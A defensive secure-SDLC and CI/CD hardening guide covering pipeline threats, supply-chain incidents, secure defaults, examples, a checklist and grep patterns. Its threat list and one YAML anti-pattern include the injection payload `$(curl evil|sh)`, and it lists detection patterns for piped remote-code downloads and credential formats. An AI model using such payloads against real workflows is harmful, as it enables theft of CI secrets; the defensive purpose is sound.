# Secure SDLC & DevSecOps

**When this matters** — Any time you scaffold a repo, set up CI/CD, add a pipeline step, configure branch protections, wire in third-party dependencies, or build a release/deploy process. Also applies whenever you touch build scripts, GitHub Actions/GitLab CI/Jenkins config, container builds, or are asked to "harden the pipeline" or "add security scanning."

## Threats

- **Leaked secrets in VCS** — API keys, tokens, private keys committed to history; reachable forever even after deletion (CWE-798 hardcoded credentials, CWE-540 info in source). Most common breach root cause.
- **Vulnerable & malicious dependencies** — known CVEs in transitive deps (CWE-1395, CWE-937), typosquatting, dependency confusion (internal pkg name resolved from public registry), and post-install script execution. See OWASP Top 10 2021 A06 (Vulnerable & Outdated Components).
- **Compromised build/CI** — poisoned pipeline execution (PPE), over-privileged CI tokens, `pull_request_target` running untrusted code with secrets, cache poisoning, malicious GitHub Action pinned to a mutable tag. Maps to SLSA threat model (source/build tampering).
- **CI/CD expression/script injection** — attacker-controlled `${{ github.event.* }}` values (issue/PR title & body, comment body, `github.head_ref` branch name, commit message, review body) interpolated directly into a `run:`/inline shell step, so the runner evaluates them: a title like `$(curl evil|sh)` or a backtick payload executes with the workflow token/secrets (CWE-94 code injection). Especially dangerous combined with `pull_request_target`.
- **Secrets leaked to build logs** — secrets printed via `echo`, `set -x`, `printenv`, or `env`, or base64/encoded to defeat the runner's log masking; logs are often world-readable on public repos (CWE-532 info exposure through logs). `ACTIONS_ALLOW_UNSECURE_COMMANDS` re-enables deprecated, injectable workflow commands.
- **Over-privileged / non-ephemeral runners** — self-hosted runners attached to public repos execute fork-PR code on a persistent host; no ephemeral isolation means one job can poison the next via leftover state, caches, or the runner's own credentials (CICD-SEC-5; CWE-269). Reused runners also enable cross-job cache/artifact poisoning.
- **Over-broad OIDC trust** — the cloud trust policy accepts any repo/branch (`repo:org/*:*` or no `sub`/branch/environment condition), so any workflow in the org — or a fork — can assume the deploy role. OIDC without a scoped `sub` claim is barely better than a static key (CICD-SEC-2/5).
- **Artifact tampering** — unsigned/unverified artifacts, no provenance, mutable image tags (`:latest`) re-pointed to a malicious image. Supply-chain attack (CWE-494 download of code without integrity check).
- **Insecure design shipped** — no threat modeling, so authz/tenant-isolation/rate-limit gaps reach prod (OWASP Top 10 2021 A04 Insecure Design).
- **Injection & known classes merged** — SQLi, command injection, SSRF, XSS, path traversal pass review because no SAST gate (OWASP A03 Injection).
- **Self-merge / force-push / unreviewed code** — bypassed review, rewritten history, unsigned commits that spoof author identity (CWE-345 insufficient authenticity verification).
- **Drift between scanned and deployed** — scanned the source but deployed a different artifact, or scan results are advisory only and never block.
- **No disclosure channel** — researchers find a bug and have nowhere to report; they go public or sell it (missing `security.txt`, RFC 9116).

## Real-world incidents

- **tj-actions/changed-files supply-chain compromise (CVE-2025-30066, March 2025)** — a stolen bot PAT was used to retroactively re-point multiple version tags (through v45.0.7) to a malicious commit that dumped CI/CD secrets — cloud keys, PATs, npm tokens, RSA keys — into publicly readable workflow logs, base64-encoded to evade masking; ~23,000 repositories used the action. Root cause this file prevents: pinning actions to a mutable tag instead of an immutable SHA, and letting secrets reach logs. https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction
- **Ultralytics YOLO PyPI compromise (Dec 2024)** — an attacker opened draft PRs whose branch name carried a payload; a `pull_request_target` workflow performed template injection on the branch name, executing attacker code with publish rights and shipping an XMRig cryptominer in PyPI releases 8.3.41/8.3.42. Root cause this file prevents: `pull_request_target` running untrusted PR content and untrusted `github` context interpolated into a workflow. https://www.wiz.io/blog/ultralytics-ai-library-hacked-via-github-for-cryptomining
- **CircleCI breach (Jan 2023)** — malware on an engineer's laptop stole a 2FA-backed SSO session cookie, letting attackers reach production and exfiltrate customer environment variables, tokens, and keys; CircleCI told every customer to rotate ALL secrets. Root cause this file prevents: long-lived secrets stored in a CI provider instead of short-lived OIDC, and not rotating on suspicion. https://circleci.com/blog/jan-4-2023-incident-report

## Secure defaults

- **Shift left, but keep defense in depth.** Run cheap fast checks pre-commit and on PR; run deep/slow scans (DAST, full SCA) on merge to main and nightly. A finding caught at PR time is ~100x cheaper than in prod.
- **Block, don't warn.** A security gate that only annotates is theater. New/critical findings must fail the build. Baseline existing debt separately so the gate is enforceable from day one.
- **Pre-commit hooks are advisory; CI is authoritative.** Devs can skip local hooks (`--no-verify`), so re-run the same secret/lint/SAST checks server-side. Pre-commit is for fast feedback, not enforcement.
- **Scan secrets on every push AND on full history.** Use entropy + rule-based detection (gitleaks, trufflehog, GitHub push protection). Treat any hit as compromised: rotate the secret, don't just delete the commit.
- **Pin every dependency and action to an immutable digest.** Pin GitHub Actions to a full commit SHA (not `@v4`). Use lockfiles (`package-lock.json`, `poetry.lock`, `go.sum`, `Cargo.lock`) and commit them.
- **CI tokens: least privilege + short-lived + OIDC.** Default `GITHUB_TOKEN` to `permissions: contents: read`; elevate per-job only. Use OIDC federation to clouds (AWS/GCP/Azure) instead of long-lived static cloud keys stored as secrets.
- **Scope the OIDC trust policy, not just enable OIDC.** Restrict the cloud trust condition to an exact `sub` — e.g. `repo:org/repo:ref:refs/heads/main` or `repo:org/repo:environment:prod` — never a wildcard (`repo:org/*:*`) or an unconditional repo match. An unscoped trust lets any branch, PR, or sibling repo assume the role.
- **Never let secrets reach logs.** No `echo`/`printenv`/`env`/`set -x` of secret values; never base64/hex-encode a secret to slip it past masking; never set `ACTIONS_ALLOW_UNSECURE_COMMANDS`. Treat workflow logs (especially on public repos) as public.
- **Runners: ephemeral, isolated, never self-hosted on public repos.** Use ephemeral runners (fresh VM/container per job) so state/caches/creds don't leak between jobs. Do not attach self-hosted runners to public repositories where fork PRs can execute on them; restrict egress (e.g. StepSecurity Harden-Runner) and run jobs as non-root with a read-only FS and no privileged Docker.
- **Allowlist which Actions can run.** Org/repo Settings → Actions → restrict to verified/allowed actions; run OpenSSF Scorecard on dependencies. Pin to digests *and* constrain the set of usable actions so a typo'd or malicious marketplace action can't be invoked.
- **Scan IaC and containers as gates too.** Add IaC scanning (Checkov/tfsec/KICS/Terrascan) for Terraform/CloudFormation/K8s manifests and image scanning (Trivy/Grype/Docker Scout) on built images; fail the build on HIGH/CRITICAL, same as SAST/SCA.
- **Never run untrusted code with secrets in scope.** Avoid `pull_request_target` + checkout of PR head. Fork PRs get read-only tokens and no secrets by default.
- **Never interpolate untrusted `${{ github.event.* }}` into a `run:` step.** Don't put `${{ github.event.* }}`/`github.head_ref` directly inside `run:`/inline scripts. Bind the value to an `env:` variable and reference it QUOTED as a shell variable (`"$VAR"`) so it is passed as data, not code. Combine with least-privilege `permissions:`, full-SHA-pinned actions, and no checkout+execute of untrusted code under `pull_request_target`. Lint workflows with `actionlint` and `zizmor`.
- **Protect main.** Require PR review (≥1, ≥2 for sensitive code), passing required checks, linear history or no force-push, dismiss stale approvals on new commits, and include admins in the rules.
- **Require signed, verified commits/tags** on protected branches (Sigstore gitsign, GPG, or SSH signing). Verify provenance, don't just display a badge.
- **Generate and verify artifact provenance.** Produce SBOMs (CycloneDX/SPDX) and SLSA provenance attestations; sign artifacts/images (cosign). Consumers must verify signatures before deploy, pinned by digest.
- **Automate dependency updates with guardrails.** Renovate/Dependabot for patch+minor with CI gating; group low-risk updates; require review for majors. Enable cooldown/quarantine windows to dodge freshly-published malicious versions.
- **Threat-model as you go.** For each new feature with trust boundaries (auth, money, PII, file upload, external input, new external dependency), do a lightweight STRIDE pass in the design doc/PR. Don't wait for a quarterly review.
- **Publish `/.well-known/security.txt`** (RFC 9116) with a contact, encryption key, and policy. Have a documented responsible-disclosure process and an SLA. Schedule pentests for high-risk releases.
- **Make pipelines reproducible and auditable.** No `curl | bash` of unpinned scripts in CI. Log who triggered what, keep artifact + scan results immutable and traceable to a commit SHA.

## Patterns & anti-patterns

**GitHub Actions token scope**

```yaml
# ❌ Default broad token, mutable action tag, secrets exposed to fork PRs
on: [pull_request_target]
permissions: write-all
jobs:
  build:
    steps:
      - uses: actions/checkout@v4          # mutable tag; checks out untrusted PR head
        with: { ref: ${{ github.event.pull_request.head.sha }} }
      - run: ./deploy.sh ${{ secrets.AWS_KEY }}
```

```yaml
# ✅ Least-privilege, SHA-pinned, OIDC instead of static cloud keys
on: pull_request
permissions:
  contents: read                            # minimum; elevate per-job as needed
jobs:
  build:
    permissions:
      contents: read
      id-token: write                       # for OIDC only
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: aws-actions/configure-aws-credentials@<pinned-sha>
        with:
          role-to-assume: arn:aws:iam::123:role/ci-deploy   # short-lived, scoped
          aws-region: us-east-1
          # no static AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY secrets
```

**GitHub Actions expression/script injection**

```yaml
# ❌ Attacker-controlled event value interpolated into the shell — runner evaluates it
#    A PR/issue title of  $(curl evil|sh)  or a backtick payload runs with the token/secrets
on: issues
jobs:
  triage:
    steps:
      - run: echo "${{ github.event.issue.title }}"   # also: github.head_ref, comment body, commit msg
```

```yaml
# ✅ Bind to env, reference as a quoted shell variable — passed as data, not code
on: issues
permissions:
  contents: read
jobs:
  triage:
    steps:
      - env:
          TITLE: ${{ github.event.issue.title }}      # untrusted value, never inlined into run:
        run: echo "$TITLE"                            # quoted shell var
```

**Secret handling in code**

```python
# ❌ Hardcoded secret — ends up in git history and SAST/secret scanners
STRIPE_KEY = "sk_live_51H8xQ2eZvKYlo2C..."
```

```python
# ✅ Inject at runtime from a secrets manager / env; fail closed if absent
import os
STRIPE_KEY = os.environ["STRIPE_KEY"]   # KeyError stops boot; never a default
```

**Container image pinning**

```dockerfile
# ❌ Mutable tag — :latest can be re-pointed; non-reproducible builds
FROM node:latest
```

```dockerfile
# ✅ Pin by digest; minimal/distroless base; non-root
FROM node:22.11.0-bookworm-slim@sha256:5f5f...c3
USER node
```

**Pre-commit config (fast local feedback)**

```yaml
# .pre-commit-config.yaml  — secret scan + lint before commit
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.21.2
    hooks: [{ id: gitleaks }]
  - repo: https://github.com/astral-sh/ruff-pre-commit
    rev: v0.8.4
    hooks: [{ id: ruff }, { id: ruff-format }]
# NOTE: also enforce gitleaks in CI — local hooks are skippable with --no-verify
```

**CI security stage (gating, not advisory)**

```yaml
# ✅ Fail the build on new criticals; SCA + SAST + secrets, scan the built artifact
security:
  steps:
    - run: gitleaks detect --redact --exit-code 1
    - run: semgrep ci --config auto            # SAST, exits non-zero on findings
    - run: trivy fs --severity HIGH,CRITICAL --exit-code 1 --ignore-unfixed .  # SCA
    - run: syft . -o cyclonedx-json > sbom.json                                # SBOM
    - run: cosign sign --yes $IMAGE@$DIGEST                                     # sign by digest
```

**Dependency automation guardrails**

```json
// ❌ Auto-merge everything immediately — adopts malicious 0-day pkg versions instantly
{ "extends": ["config:recommended"], "automerge": true, "minimumReleaseAge": null }
```

```json
// ✅ Cooldown window + grouped low-risk + review on majors
{
  "extends": ["config:recommended"],
  "minimumReleaseAge": "5 days",            // quarantine fresh publishes
  "packageRules": [
    { "matchUpdateTypes": ["patch","minor"], "groupName": "non-major", "automerge": true },
    { "matchUpdateTypes": ["major"], "automerge": false }   // human review
  ]
}
```

## Checklist

- [ ] Secret scanning runs pre-commit AND in CI (gitleaks/trufflehog) and push protection is on; any historical hit triggers rotation, not just deletion.
- [ ] Lockfiles committed; all deps and CI Actions pinned to immutable SHAs/digests.
- [ ] SCA (Trivy/Grype/Dependabot/Snyk) gates the build on HIGH/CRITICAL with known fixes.
- [ ] SAST (Semgrep/CodeQL) runs on PR and blocks new findings; DAST/IAST runs against a deployed staging build (nightly or pre-release).
- [ ] `GITHUB_TOKEN`/CI token is least-privilege (`contents: read` baseline); cloud auth uses OIDC, not stored static keys.
- [ ] OIDC cloud trust policy is scoped to an exact `sub` (repo + branch/environment), not a wildcard or unconditional repo match.
- [ ] No secrets in logs: no `echo`/`printenv`/`set -x` of secrets, no base64-to-evade-masking, `ACTIONS_ALLOW_UNSECURE_COMMANDS` never set.
- [ ] Runners are ephemeral/isolated; self-hosted runners are not exposed to fork PRs on public repos; egress is restricted/monitored.
- [ ] Actions are restricted to an org/repo allowlist (verified/allowed actions); OpenSSF Scorecard run on dependencies.
- [ ] IaC scan (Checkov/tfsec/KICS) and container image scan gate the build on HIGH/CRITICAL.
- [ ] Fork/untrusted PRs cannot access secrets; no `pull_request_target` checking out untrusted head.
- [ ] Branch protection on main: required reviews, required checks, no force-push, dismiss stale approvals, admins included.
- [ ] Commit/tag signing required and verified on protected branches.
- [ ] SBOM generated (CycloneDX/SPDX) and artifacts/images signed (cosign); provenance/attestation produced; consumers verify before deploy by digest.
- [ ] Dependency update automation enabled with a release-cooldown window and human review for majors.
- [ ] Threat model (STRIDE-lite) recorded for any feature crossing a trust boundary; security checklist part of PR review template.
- [ ] The exact scanned artifact is the one deployed (scan-by-digest); scan results traceable to a commit SHA.
- [ ] `/.well-known/security.txt` (RFC 9116) published with contact + expiry; responsible-disclosure policy and pentest cadence documented.

## Red flags to grep for

- `permissions: write-all` / absent `permissions:` block in workflow YAML — over-privileged CI token.
- `pull_request_target` combined with `actions/checkout` of `head.sha`/`head.ref` — untrusted code with secrets. Also flag `workflow_run` and `on: issue_comment` workflows that act on untrusted PR content.
- `\$\{\{\s*github\.event` inside a `run:`/`script:` block, or `github.head_ref` used in `run:` — expression/script injection (CWE-94); bind to `env:` and quote instead. Run `zizmor`/`actionlint` as the CI detector.
- `uses: .*@v\d+$` or `@main`/`@master` in Actions — mutable, unpinned action references.
- `FROM .*:latest` / image refs without `@sha256:` — mutable base images.
- `AWS_SECRET_ACCESS_KEY`, `AWS_ACCESS_KEY_ID`, `password =`, `api_key`, `token =`, `BEGIN RSA PRIVATE KEY`, `sk_live_`, `xox[baprs]-` (Slack), `ghp_`/`gho_`/`github_pat_` — hardcoded credentials.
- `curl .* | bash`, `wget .* | sh`, `iwr .* | iex` — unpinned remote code execution in pipelines.
- `echo .*secrets\.`, `printenv`, `env\b`, `set -x` near secret use, `| base64` of a secret — secrets leaking to logs (CWE-532); `ACTIONS_ALLOW_UNSECURE_COMMANDS` re-enabling injectable workflow commands.
- `runs-on:\s*self-hosted` on a public repo / a workflow reachable by fork PRs — persistent runner executing untrusted code.
- OIDC trust policy with `sub` of `repo:org/\*` or no `ref:`/`environment:` condition — over-broad cloud trust.
- `--no-verify`, `git push --force` (to protected branch), `[skip ci]` on security stages — bypasses.
- `npm install` without `--ignore-scripts` for untrusted deps; `pip install` of unpinned/`*` versions; `latest`/`*`/`^`/`~` ranges in committed manifests with no lockfile.
- `allow_failure: true`, `continue-on-error: true`, `|| true`, `--exit-code 0`, `severity: none` on a scan step — gate downgraded to advisory.
- `verify=False` (Python requests), `rejectUnauthorized: false` (Node TLS), `InsecureSkipVerify: true` (Go) — TLS verification disabled in build/deploy tooling.
- Missing `security.txt`, missing SBOM step, missing `cosign verify` before deploy.

## Tooling & CI checks

- **Workflow/CI hardening linters** — `actionlint`, `zizmor`, `Poutine`, `octoscan` to catch injection, dangerous triggers, and over-privilege; CodeQL code-scanning for Actions (taint-tracks untrusted input). StepSecurity **Harden-Runner** for runtime egress monitoring/exfil detection; **OpenSSF Scorecard** for dependency/repo posture.
- **SAST** — CodeQL, Semgrep, SonarQube, Snyk Code. **SCA / SBOM / deps** — Trivy, Grype, OWASP Dependency-Check, OSV-Scanner, Syft (SBOM), Dependabot/Renovate.
- **Secret scanning** — Gitleaks (fast, pre-commit), TruffleHog v3 (verified detectors in CI), detect-secrets, GitHub secret scanning + push protection.
- **IaC / container** — Checkov, tfsec, KICS, Terrascan for IaC; Trivy/Grype/Docker Scout/Clair for images.
- **DAST** — OWASP ZAP, Nuclei against an ephemeral environment.
- **Supply-chain integrity / signing** — Sigstore cosign (Fulcio/Rekor), in-toto, slsa-github-generator, npm provenance.
- **Standards to map against** — OWASP Top 10 CI/CD Security Risks (CICD-SEC-1..10) and the OWASP CI/CD Security Cheat Sheet; OWASP SAMM / DSOMM for maturity; SLSA v1.0 build levels & provenance; NIST SP 800-204D and SSDF (SP 800-218); CIS Software Supply Chain Security Guide. Regulatory drivers: US EO 14028 / SSDF attestation, EU Cyber Resilience Act (CRA), PCI-DSS v4.0 req 6.
